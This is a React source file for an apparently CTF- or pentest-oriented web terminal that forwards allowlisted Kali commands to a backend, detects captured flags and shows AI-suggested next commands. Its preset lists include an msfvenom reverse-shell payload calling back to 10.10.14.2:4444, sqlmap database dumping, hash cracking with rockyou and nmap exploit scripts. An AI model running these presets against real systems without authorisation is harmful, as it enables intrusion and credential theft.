import React, { useState, useRef, useEffect, useCallback } from 'react';
import { useTenantStorage } from '../hooks/useTenantStorage';
import {
  getTerminalCommands,
  getTerminalHistory,
  getTerminalSuggestions,
  execTerminal,
  captureRedFlag,
} from '../services/api';
import {
  Terminal as TermIcon, Zap, Shield, Sword, Globe, Code, Cpu, ChevronRight,
  Activity, Copy, Trash2, Eye, Key, Search, Flag, Download, History as HistoryIcon,
  Target, Check, Lock, Unlock, X, Play
} from 'lucide-react';

const NMAP_CMDS = [
  { label: 'nmap -sV -sC -O TARGET', cmd: 'nmap -sV -sC -O TARGET' },
  { label: 'nmap stealth full scan', cmd: 'nmap -sS -p- --min-rate 5000 TARGET' },
  { label: 'nmap UDP top 200', cmd: 'nmap -sU --top-ports 200 -T4 TARGET' },
  { label: 'nmap vuln scripts', cmd: 'nmap --script vuln,exploit,auth -T4 TARGET' },
];
const MSF_CMDS = [
  { label: 'msfconsole -q', cmd: 'msfconsole -q' },
  { label: 'searchsploit service', cmd: 'searchsploit TARGET' },
  { label: 'msfvenom linux x64 payload', cmd: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f elf -o shell.elf' },
];
const WEB_CMDS = [
  { label: 'nikto web scan', cmd: 'nikto -h http://TARGET -Tuning 13' },
  { label: 'sqlmap dump DBs', cmd: 'sqlmap -u "http://TARGET/?id=1" --dbs --batch' },
  { label: 'gobuster dir fuzz', cmd: 'gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt' },
  { label: 'feroxbuster recursive', cmd: 'feroxbuster -u http://TARGET' },
];
const POST_CMDS = [
  { label: 'enum4linux -a', cmd: 'enum4linux -a TARGET' },
  { label: 'cat /etc/os-release', cmd: 'cat /etc/os-release' },
  { label: 'whoami && id', cmd: 'id' },
];
const FORENSICS_CMDS = [
  { label: 'strings binary', cmd: 'strings ./file | head -50' },
  { label: 'exiftool metadata', cmd: 'exiftool ./file' },
  { label: 'binwalk extract', cmd: 'binwalk -Me ./firmware.bin' },
];
const PASSWORD_CMDS = [
  { label: 'john crack', cmd: 'john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt' },
  { label: 'hashcat md5', cmd: 'hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt' },
  { label: 'crunch wordlist', cmd: 'crunch 8 10 abcdef123 -o wordlist.txt' },
];
const OSINT_CMDS = [
  { label: 'theHarvester', cmd: 'theHarvester -d TARGET -b google' },
  { label: 'dnsrecon -d', cmd: 'dnsrecon -d TARGET' },
  { label: 'whois TARGET', cmd: 'whois TARGET' },
];

const DEFAULT_ALLOWED = [
  'nmap', 'masscan', 'rustscan', 'nikto', 'whatweb', 'wpscan', 'gobuster', 'dirb',
  'dirbuster', 'ffuf', 'wfuzz', 'dalfox', 'nuclei', 'enum4linux', 'fierce', 'dnsenum',
  'dnsrecon', 'whois', 'dig', 'host', 'nslookup', 'theHarvester', 'recon-ng',
  'ping', 'traceroute', 'arp-scan', 'netdiscover', 'feroxbuster', 'httpx', 'dirsearch', 'katana',
  'sqlmap', 'hydra', 'medusa', 'hashcat', 'john', 'crunch', 'searchsploit', 'msfvenom',
  'strings', 'binwalk', 'exiftool', 'file', 'objdump', 'nm', 'readelf', 'gdb', 'radare2',
  'ls', 'cat', 'grep', 'awk', 'sed', 'echo', 'whoami', 'id', 'env', 'find', 'which', 'head', 'tail', 'wc'
];

interface TerminalProps {
  call?: (url: string, method?: string, body?: any) => Promise<any>;
  backendOnline?: boolean;
  onAsk?: (prompt: string) => void;
}

export default function Terminal({ call, backendOnline, onAsk }: TerminalProps) {
  const [lines, setLines] = useState<any[]>([
    { type: 'text-nexus-blue font-bold', text: '┌──(root㉿cyberai)-[~]' },
    { type: 'text-nexus-blue font-bold', text: '└─# Initialize Enterprise Console...' },
    { type: 'text-text-dim italic', text: 'Authentication successful. Central Execution Gate (P1-B) active.' },
    { type: 'text-cyber-lime', text: '[+] Neural Link Status: INTEGRATED | Autocomplete & Target Sync Ready' },
  ]);
  const [input, setInput] = useState('');
  const [busy, setBusy] = useState(false);
  const [suggestions, setSuggestions] = useState<any[]>([]);
  const [allowedCmds, setAllowedCmds] = useState<string[]>(DEFAULT_ALLOWED);
  const sliceTerminalHistory = useCallback((items: string[]) => items.slice(-100), []);
  const [activeTarget, setActiveTarget] = useTenantStorage<string>('cyberai_active_target', '192.168.1.1', {
    isRawString: true,
  });
  const [cmdHistory, setCmdHistory] = useTenantStorage<string[]>('cyberai_terminal_history', [], {
    transformBeforeSave: sliceTerminalHistory,
  });
  const [serverHistory, setServerHistory] = useState<any[]>([]);
  const [showHistoryModal, setShowHistoryModal] = useState(false);
  const [autoScroll, setAutoScroll] = useState(true);
  const [copiedNotification, setCopiedNotification] = useState(false);
  const [historyIdx, setHistoryIdx] = useState(-1);
  const termRef = useRef<HTMLDivElement>(null);
  const inputRef = useRef<HTMLInputElement>(null);

  useEffect(() => {
    if (autoScroll && termRef.current) {
      termRef.current.scrollTop = termRef.current.scrollHeight;
    }
  }, [lines, autoScroll]);

  // Load allowed commands catalog & history from backend
  useEffect(() => {
    if (backendOnline) {
      getTerminalCommands(call).then(res => {
        if (res?.commands && Array.isArray(res.commands)) {
          setAllowedCmds(res.commands);
        }
      }).catch(() => {});

      getTerminalHistory('?limit=25', call).then(res => {
        if (res?.history && Array.isArray(res.history)) {
          setServerHistory(res.history);
        }
      }).catch(() => {});

      getTerminalSuggestions(call).then(res => {
        if (res?.suggestions) setSuggestions(res.suggestions);
      }).catch(() => {});
    }
  }, [backendOnline, call]);

  // WebSocket / Custom Event listeners
  useEffect(() => {
    const handler = (e: any) => {
      const ev = e.detail;
      if (!ev) return;

      if (ev.type === 'AI_SUGGESTION') {
        setLines(prev => [...prev, {
          type: 'bg-purple-900/10 border border-purple-500/20 p-2 rounded-lg my-1',
          text: (
            <div className="flex flex-col gap-1">
               <div className="flex items-center gap-2 text-purple-400 font-bold text-[9px] uppercase">
                  <Zap className="w-3 h-3" /> Autonomous Reasoning
               </div>
               <div className="text-slate-200 text-[11px] italic">{ev.suggestion}</div>
            </div>
          ),
          suggestion_data: ev
        }]);
      }

      if (ev.type === 'nexus_update' && ev.data) {
        const { event, data } = ev.data;
        if (event === 'step_start') {
          addLine('text-nexus-blue font-bold mt-4', '┌──(autonomous㉿nexus)-[mission]');
          addLine('text-white font-mono', `└─# ${data.command} (${data.tool})`);
          setBusy(true);
        }
        if (event === 'step_output') {
          addLine('text-slate-300 font-mono text-[13px]', data.line.replace(/\n$/, ''));
        }
        if (event === 'step_end') {
          setBusy(false);
          const color = data.status === 'done' ? 'text-cyber-lime' : 'text-alert-red';
          addLine(`${color} font-bold text-[14px] mt-1`, `[${data.status === 'done' ? '✓' : '✗'}] STEP COMPLETE: ${data.status.toUpperCase()}`);
        }
      }
    };

    window.addEventListener('cyberai:ws', handler);
    return () => window.removeEventListener('cyberai:ws', handler);
  }, []);

  useEffect(() => {
    const handler = (e: any) => { if (e.detail) run(e.detail); };
    window.addEventListener('cyberai:exec', handler);
    return () => window.removeEventListener('cyberai:exec', handler);
  }, [activeTarget]);

  const addLine = (type: string, text: any) => setLines(prev => [...prev, { type, text }]);

  // Replace TARGET tokens in commands
  const formatCmdWithTarget = (cmd: string) => {
    return cmd
      .replace(/TARGET/g, activeTarget)
      .replace(/192\.168\.1\.1/g, activeTarget)
      .replace(/example\.com/g, activeTarget);
  };

  const run = async (cmdOverride?: string) => {
    const rawCmd = (cmdOverride || input).trim();
    if (!rawCmd || busy) return;

    // Handle client-side 'clear'
    if (rawCmd.toLowerCase() === 'clear') {
      setLines([]);
      setInput('');
      return;
    }

    addLine('text-nexus-blue font-bold', '┌──(root㉿cyberai)-[~]');
    addLine('text-white font-mono', `└─# ${rawCmd}`);
    if (!cmdOverride) {
      setInput('');
      setCmdHistory(prev => [...prev.filter(c => c !== rawCmd), rawCmd]);
      setHistoryIdx(-1);
    }
    setBusy(true);

    if (backendOnline) {
      try {
        const res = await execTerminal({ command: rawCmd }, call);
        if (res) {
          const rawOutput = res.output || res.stdout || res.stderr || '';
          if (rawOutput) {
            rawOutput.split('\n').slice(0, 150).forEach((line: string) => {
               if (line.trim()) {
                 const lineCls = (res.status === 'blocked' || res.status === 'error')
                   ? 'text-alert-red font-mono text-[13px]'
                   : 'text-slate-300 font-mono text-[13px]';
                 addLine(lineCls, line);
               }
            });

            // Inline detection of captured CTF flags in output
            const flagPattern = /(?:flag|THM|HTB|CTF)\{[^}]+\}/gi;
            const foundFlags = rawOutput.match(flagPattern);
            if (foundFlags && foundFlags.length > 0) {
              const uniqueFlag = foundFlags[0];
              addLine('text-gold font-bold text-[13px] bg-amber-500/10 border border-amber-500/30 p-2 rounded my-1 flex items-center justify-between', (
                <div className="flex items-center justify-between w-full">
                  <span className="flex items-center gap-2">
                    <Flag className="w-4 h-4 text-gold inline" />
                    <strong>FLAG IDENTIFIED:</strong> {uniqueFlag}
                  </span>
                  <button
                    onClick={() => submitLootDirect(uniqueFlag)}
                    className="px-2.5 py-1 bg-gold/20 hover:bg-gold/40 border border-gold/40 rounded text-gold text-[11px] font-bold transition-all"
                  >
                    Submit Loot (+100)
                  </button>
                </div>
              ));
            }
          }
          if (res.status === 'blocked') {
            addLine('text-alert-red font-bold text-[13px]', `[✗] COMMAND BLOCKED: ${res.output || 'Security policy rejection'}`);
          } else if (res.status === 'error' || (typeof res.returncode === 'number' && res.returncode !== 0)) {
            addLine('text-amber-400 font-bold text-[13px]', `[!] EXECUTION FINISHED WITH EXIT CODE ${res.returncode ?? 1} (${res.elapsed ?? 0}s)`);
          } else {
            addLine('text-cyber-lime font-bold text-[14px]', `[✓] EXECUTION COMPLETE (${res.elapsed ?? 0}s)`);
          }

          // Refresh server history in background
          getTerminalHistory('?limit=25', call).then(hRes => {
            if (hRes?.history) setServerHistory(hRes.history);
          }).catch(() => {});
        } else {
          addLine('text-alert-red font-bold', '[!] COMMAND FAILED: Backend returned an empty response.');
        }
      } catch (err: any) {
        addLine('text-alert-red font-bold', `[!] BACKEND ERROR: ${err?.message || 'Failed to communicate with AegisCore execution gate'}`);
      }
    } else {
      addLine('text-alert-red font-bold', '[!] OFFLINE MODE: AegisCore backend is unreachable on port 8005.');
    }
    setBusy(false);
  };

  const submitLootDirect = async (flagStr: string) => {
    if (!backendOnline) return;
    try {
      const res = await captureRedFlag({
        target: activeTarget || '127.0.0.1',
        flag: flagStr,
        flag_type: flagStr.toLowerCase().includes('user') ? 'user' : 'root'
      }, call);
      if (res?.proof) {
        addLine('text-cyber-lime font-bold font-mono', `[🚩] LOOT RECORDED: +${res.points_awarded || 100} PTS! HMAC Proof: ${res.proof.slice(0, 24)}...`);
      } else {
        addLine('text-cyber-lime font-bold font-mono', `[🚩] Flag registered: ${flagStr}`);
      }
      window.dispatchEvent(new CustomEvent('cyberai:flag_found', { detail: { flag: flagStr } }));
    } catch (err: any) {
      addLine('text-amber-400 font-mono', `[!] Flag capture error: ${err?.message || 'Failed'}`);
    }
  };

  const inject = (cmd: string) => {
    const formatted = formatCmdWithTarget(cmd);
    setInput(formatted);
    setHistoryIdx(-1);
    if (inputRef.current) inputRef.current.focus();
  };

  const clearOutput = () => setLines([]);

  const copyOutput = () => {
    const text = lines.map(l => typeof l.text === 'string' ? l.text : '').join('\n');
    navigator.clipboard.writeText(text);
    setCopiedNotification(true);
    setTimeout(() => setCopiedNotification(false), 2000);
  };

  const exportSessionLog = () => {
    const logHeader = [
      '========================================================================',
      '       AEGISCORE / CYBERAI ENTERPRISE TERMINAL SESSION LOG',
      `Exported: ${new Date().toISOString()}`,
      `Active Target: ${activeTarget}`,
      '========================================================================\n\n'
    ].join('\n');
    const logBody = lines.map(l => (typeof l.text === 'string' ? l.text : '')).join('\n');
    const blob = new Blob([logHeader + logBody], { type: 'text/plain' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `terminal-session-${activeTarget.replace(/[^a-zA-Z0-9.-]/g, '_')}-${Date.now()}.log`;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  const extractFlag = () => {
    const fullText = lines.map(l => typeof l.text === 'string' ? l.text : '').join('\n');
    const flagPattern = /(?:flag|THM|HTB|CTF)\{[^}]+\}/gi;
    const matches = fullText.match(flagPattern);
    if (matches && matches.length > 0) {
      const uniqueFlags = [...new Set(matches)];
      uniqueFlags.forEach(f => {
        addLine('text-cyber-lime font-mono', `[🚩] Flag extracted: ${f}`);
        submitLootDirect(f);
      });
      window.dispatchEvent(new CustomEvent('cyberai:nav', { detail: { tab: 'ctf' } }));
    } else {
      addLine('text-orange-400 font-mono', '[!] No flag pattern found in current terminal output.');
    }
  };

  const handleKeyDown = (e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === 'Enter') {
      run();
    } else if (e.key === 'Tab') {
      e.preventDefault();
      if (!input.trim()) return;
      const tokens = input.trim().split(' ');
      const prefix = tokens[0].toLowerCase();
      if (tokens.length === 1) {
        const matches = allowedCmds.filter(c => c.startsWith(prefix));
        if (matches.length === 1) {
          setInput(matches[0] + ' ');
        } else if (matches.length > 1) {
          addLine('text-text-dim text-[11px] font-mono', `Matching: ${matches.slice(0, 10).join('  ')}${matches.length > 10 ? ' ...' : ''}`);
        }
      }
    } else if (e.key === 'l' && (e.ctrlKey || e.metaKey)) {
      e.preventDefault();
      clearOutput();
    } else if (e.key === 'ArrowUp') {
      e.preventDefault();
      if (cmdHistory.length === 0) return;
      const newIdx = historyIdx === -1 ? cmdHistory.length - 1 : Math.max(0, historyIdx - 1);
      setHistoryIdx(newIdx);
      setInput(cmdHistory[newIdx]);
    } else if (e.key === 'ArrowDown') {
      e.preventDefault();
      if (historyIdx === -1) return;
      const newIdx = historyIdx + 1;
      if (newIdx >= cmdHistory.length) {
        setHistoryIdx(-1);
        setInput('');
      } else {
        setHistoryIdx(newIdx);
        setInput(cmdHistory[newIdx]);
      }
    }
  };

  return (
    <div className="space-y-6 animate-in fade-in duration-500 relative">

      {/* HUD Header */}
      <div className="flex flex-col md:flex-row justify-between items-start md:items-center gap-4 mb-2">
        <div>
          <h2 className="text-3xl font-bold text-white mb-1 uppercase tracking-tight italic">Enterprise Console</h2>
          <p className="text-sm text-text-dim flex items-center gap-2">
            <TermIcon className="w-3.5 h-3.5 text-nexus-blue" />
            Direct Kali Linux Access |
            <span className={backendOnline ? 'text-cyber-lime' : 'text-alert-red'}>
               System {backendOnline ? 'Linked' : 'Disconnected'}
            </span>
            <span className="text-slate-600">|</span>
            <span className="text-slate-400 font-mono text-xs">{allowedCmds.length} tools allowlisted</span>
            {cmdHistory.length > 0 && <span className="text-slate-600">| {cmdHistory.length} local history</span>}
          </p>
        </div>

        {/* Active Target Selector in Header */}
        <div className="flex items-center gap-3 bg-panel/40 border border-slate-800/80 rounded-xl px-3 py-1.5 backdrop-blur-md">
          <div className="flex items-center gap-1.5 text-nexus-blue font-bold text-xs uppercase tracking-wider">
            <Target className="w-4 h-4" /> Active Target:
          </div>
          <input
            type="text"
            className="bg-black/40 border border-slate-700/60 rounded px-2.5 py-1 text-xs font-mono text-white focus:outline-none focus:border-nexus-blue w-36"
            value={activeTarget}
            onChange={(e) => setActiveTarget(e.target.value)}
            placeholder="IP or Hostname"
          />
        </div>
      </div>

      <div className="grid grid-cols-1 xl:grid-cols-4 gap-6 h-[850px]">

        {/* Terminal Viewport */}
        <div className="xl:col-span-3 bg-panel/30 backdrop-blur-md border border-slate-800/50 rounded-2xl flex flex-col shadow-2xl relative overflow-hidden">
           {/* CRT Scanline Overlay */}
           <div className="absolute inset-0 pointer-events-none opacity-[0.05] z-30" style={{ backgroundImage: 'linear-gradient(rgba(18, 16, 16, 0) 50%, rgba(0, 0, 0, 0.25) 50%), linear-gradient(90deg, rgba(255, 0, 0, 0.06), rgba(0, 255, 0, 0.02), rgba(0, 0, 255, 0.06))', backgroundSize: '100% 2px, 3px 100%' }}></div>

           {/* Terminal Toolbar */}
           <div className="p-2.5 border-b border-slate-800/50 bg-slate-900/60 flex justify-between items-center z-10 shrink-0">
             <div className="flex items-center gap-3">
               <span className="text-[10px] font-mono text-slate-500">{lines.length} lines</span>
               <span className="text-slate-700">|</span>
               <span className="text-[10px] font-mono text-nexus-blue">Target: {activeTarget}</span>
             </div>

             <div className="flex items-center gap-1.5">
               {/* Auto-Scroll Toggle */}
               <button
                 onClick={() => setAutoScroll(!autoScroll)}
                 className={`p-1.5 rounded transition-colors ${autoScroll ? 'text-cyber-lime hover:bg-cyber-lime/10' : 'text-slate-500 hover:bg-white/5'}`}
                 title={autoScroll ? 'Auto-scroll ON (click to lock)' : 'Auto-scroll LOCKED (click to resume)'}
               >
                 {autoScroll ? <Unlock className="w-3.5 h-3.5" /> : <Lock className="w-3.5 h-3.5" />}
               </button>

               {/* Audit History Drawer Toggle */}
               <button
                 onClick={() => setShowHistoryModal(!showHistoryModal)}
                 className="p-1.5 text-slate-400 hover:text-nexus-blue hover:bg-white/5 rounded transition-colors"
                 title="View Server Audit History"
               >
                 <HistoryIcon className="w-3.5 h-3.5" />
               </button>

               {/* Export Session Log */}
               <button
                 onClick={exportSessionLog}
                 className="p-1.5 text-slate-400 hover:text-nexus-blue hover:bg-white/5 rounded transition-colors"
                 title="Export Session Transcript (.log)"
               >
                 <Download className="w-3.5 h-3.5" />
               </button>

               {/* Copy Output */}
               <button
                 onClick={copyOutput}
                 className="p-1.5 text-slate-400 hover:text-cyber-lime hover:bg-white/5 rounded transition-colors relative"
                 title="Copy entire output"
               >
                 {copiedNotification ? <Check className="w-3.5 h-3.5 text-cyber-lime" /> : <Copy className="w-3.5 h-3.5" />}
               </button>

               {/* Clear Output */}
               <button
                 onClick={clearOutput}
                 className="p-1.5 text-slate-400 hover:text-alert-red hover:bg-white/5 rounded transition-colors"
                 title="Clear output (Ctrl+L)"
               >
                 <Trash2 className="w-3.5 h-3.5" />
               </button>

               {/* Extract Flag */}
               <button
                 onClick={extractFlag}
                 className="p-1.5 text-slate-400 hover:text-gold hover:bg-white/5 rounded transition-colors"
                 title="Scan & Extract CTF flag"
               >
                 <Flag className="w-3.5 h-3.5" />
               </button>
             </div>
           </div>

           {/* Scrollable Terminal Output Body */}
           <div className="flex-1 p-6 overflow-y-auto font-mono text-[13px] leading-relaxed custom-scrollbar bg-black/40" ref={termRef}>
              {lines.length === 0 ? (
                <div className="flex flex-col items-center justify-center h-full text-slate-600 italic text-xs gap-2">
                  <span>Terminal cleared. Enter a command or select a quick tool from the arsenal.</span>
                  <span className="text-[10px] text-slate-700">Tip: Press Tab for command completion • Ctrl+L to clear screen</span>
                </div>
              ) : (
                lines.map((l, i) => (
                  <div key={i} className={l.type}>
                    {l.text}
                  </div>
                ))
              )}
              {busy && (
                 <div className="text-orange-400 animate-pulse mt-2 flex items-center gap-2 font-mono text-xs">
                    <Activity className="w-3.5 h-3.5" /> EXECUTING COMMAND VIA EXECUTION GATE...
                 </div>
              )}
           </div>

           {/* Interactive Prompt & AI Suggestions Bottom Bar */}
           <div className="p-4 bg-deep/80 border-t border-slate-800/50 flex flex-col gap-3 z-40">

              {/* Tactical Suggestions Bar */}
              <div id="tactical-suggestions" className="flex items-center gap-3 overflow-x-auto pb-1 custom-scrollbar">
                 <div className="flex items-center gap-2 text-[10px] font-black text-purple-400 uppercase tracking-widest shrink-0">
                    <Zap className="w-3 h-3" /> Intel:
                 </div>
                 <div className="flex gap-2">
                    {lines.filter(l => l.suggestion_data).map((l, i) => (
                       <button
                         key={i}
                         onClick={() => setInput(l.suggestion_data.next_command)}
                         className="px-3 py-1.5 bg-purple-900/30 hover:bg-purple-900/50 border border-purple-500/30 rounded-full text-[10px] text-white font-medium whitespace-nowrap transition-all active:scale-95 flex items-center gap-2"
                       >
                          <Activity className="w-3 h-3 text-purple-400" />
                          {l.suggestion_data.next_command}
                       </button>
                    ))}
                    {lines.filter(l => l.suggestion_data).length === 0 && (
                       <span className="text-[10px] text-slate-600 italic">Awaiting AI tactical reasoning...</span>
                    )}
                 </div>
              </div>

              {/* Command Input Row */}
              <div className="flex items-center gap-3">
                 <span className="text-nexus-blue font-black font-mono text-sm shrink-0">#&#62;</span>
                 <input
                    ref={inputRef}
                    autoFocus
                    className="flex-1 bg-transparent border-none outline-none text-white font-mono text-sm placeholder:text-slate-700"
                    placeholder="Enter Kali command (e.g. nmap, nikto, sqlmap, gobuster)... Press Tab to complete"
                    value={input}
                    onChange={e => setInput(e.target.value)}
                    onKeyDown={handleKeyDown}
                 />
                 <button
                    onClick={() => run()}
                    disabled={busy}
                    className="px-6 py-2 bg-nexus-blue text-white rounded-lg font-black text-xs uppercase tracking-widest hover:bg-blue-700 active:scale-95 disabled:opacity-50 transition-all shadow-[0_0_15px_rgba(56,189,248,0.2)] flex items-center gap-1.5"
                 >
                   <Play className="w-3 h-3 fill-current" />
                   {busy ? 'Busy' : 'Run'}
                 </button>
              </div>
           </div>
        </div>

        {/* Quick Commands & Arsenal Sidebar */}
        <div className="space-y-4 overflow-y-auto custom-scrollbar">

           {/* AI Skills / Suggested Tools */}
           {suggestions.length > 0 && (
             <div className="bg-purple-900/10 border border-purple-500/20 rounded-2xl p-4">
                <h4 className="text-[10px] font-black text-purple-400 uppercase tracking-widest mb-3 flex items-center gap-2">
                   <Zap className="w-3 h-3" /> Autonomous Skills
                </h4>
                <div className="space-y-2">
                   {suggestions.map((s, i) => (
                     <button
                       key={i}
                       onClick={() => {
                         if (onAsk) {
                           onAsk(`How should I configure and execute skill module '${s.name}' against target ${activeTarget}?`);
                         } else {
                           inject(s.command || s.name);
                         }
                       }}
                       className="w-full text-left p-2.5 bg-purple-900/20 hover:bg-purple-900/40 border border-purple-500/30 rounded-xl transition-all"
                     >
                        <div className="text-[10px] text-white font-bold">{s.name}</div>
                        <div className="text-[8px] text-purple-300 font-mono truncate opacity-70">{s.file}</div>
                     </button>
                   ))}
                </div>
             </div>
           )}

           {/* Categorized Quick Execution Presets */}
           {[
             { label: 'NMAP Arsenal', icon: <Globe className="w-3 h-3" />, cmds: NMAP_CMDS, color: 'text-nexus-blue' },
             { label: 'MSF & Payloads', icon: <Sword className="w-3 h-3" />, cmds: MSF_CMDS, color: 'text-alert-red' },
             { label: 'Web Attacks', icon: <Code className="w-3 h-3" />, cmds: WEB_CMDS, color: 'text-cyber-lime' },
             { label: 'Post-Exploitation', icon: <Shield className="w-3 h-3" />, cmds: POST_CMDS, color: 'text-orange-400' },
             { label: 'Forensics & RE', icon: <Eye className="w-3 h-3" />, cmds: FORENSICS_CMDS, color: 'text-purple-400' },
             { label: 'Password Attacks', icon: <Key className="w-3 h-3" />, cmds: PASSWORD_CMDS, color: 'text-yellow-400' },
             { label: 'OSINT & Recon', icon: <Search className="w-3 h-3" />, cmds: OSINT_CMDS, color: 'text-cyan-400' },
           ].map((g, i) => (
             <div key={i} className="bg-panel/20 backdrop-blur-md border border-slate-800/50 rounded-2xl p-4">
                <h4 className={`text-[10px] font-black ${g.color} uppercase tracking-widest mb-3 flex items-center gap-2`}>
                   {g.icon} {g.label}
                </h4>
                <div className="space-y-1">
                   {g.cmds.map((c, idx) => {
                     const formatted = formatCmdWithTarget(c.cmd);
                     return (
                       <button
                         key={idx}
                         onClick={() => inject(formatted)}
                         className="w-full text-left px-3 py-2 hover:bg-white/5 rounded-lg text-[10px] text-text-dim hover:text-white transition-all font-mono flex items-center justify-between group"
                         title={formatted}
                       >
                          <span className="truncate">{formatCmdWithTarget(c.label)}</span>
                          <ChevronRight className="w-3 h-3 opacity-0 group-hover:opacity-100 transition-all text-nexus-blue shrink-0" />
                       </button>
                     );
                   })}
                </div>
             </div>
           ))}
        </div>

      </div>

      {/* Server Audit History Modal */}
      {showHistoryModal && (
        <div className="fixed inset-0 z-50 bg-black/70 backdrop-blur-sm flex items-center justify-center p-4">
          <div className="bg-slate-900 border border-slate-800 rounded-2xl max-w-2xl w-full p-6 space-y-4 shadow-2xl">
            <div className="flex justify-between items-center border-b border-slate-800 pb-3">
              <div className="flex items-center gap-2">
                <HistoryIcon className="w-5 h-5 text-nexus-blue" />
                <h3 className="text-lg font-bold text-white uppercase tracking-wider">Console Audit History</h3>
              </div>
              <button
                onClick={() => setShowHistoryModal(false)}
                className="text-slate-400 hover:text-white p-1"
              >
                <X className="w-5 h-5" />
              </button>
            </div>

            <div className="max-h-96 overflow-y-auto custom-scrollbar space-y-2">
              {serverHistory.length === 0 ? (
                <div className="text-center py-8 text-slate-500 text-xs font-mono">No server audit logs recorded yet.</div>
              ) : (
                serverHistory.map((h, i) => (
                  <div key={i} className="p-3 bg-panel/30 border border-slate-800/80 rounded-xl flex items-center justify-between hover:border-slate-700 transition-all">
                    <div className="space-y-1">
                      <div className="text-xs font-mono text-white font-bold">{h.command}</div>
                      <div className="flex items-center gap-3 text-[10px] text-slate-500 font-mono">
                        <span>{h.timestamp ? new Date(h.timestamp).toLocaleTimeString() : 'Recent'}</span>
                        <span>•</span>
                        <span className={h.status === 'blocked' ? 'text-alert-red' : h.status === 'error' ? 'text-amber-400' : 'text-cyber-lime'}>
                          {h.status?.toUpperCase() || 'SUCCESS'}
                        </span>
                        {h.username && <span>• user: {h.username}</span>}
                      </div>
                    </div>
                    <button
                      onClick={() => {
                        inject(h.command);
                        setShowHistoryModal(false);
                      }}
                      className="px-2.5 py-1 bg-nexus-blue/20 hover:bg-nexus-blue/40 border border-nexus-blue/40 text-nexus-blue rounded text-[11px] font-mono transition-all"
                    >
                      Load
                    </button>
                  </div>
                ))
              )}
            </div>

            <div className="flex justify-between items-center pt-2 text-[10px] text-slate-500 font-mono">
              <span>Audited through centralized AegisCore compliance log</span>
              <button
                onClick={() => setShowHistoryModal(false)}
                className="px-4 py-1.5 bg-slate-800 hover:bg-slate-700 text-white rounded-lg text-xs"
              >
                Close
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
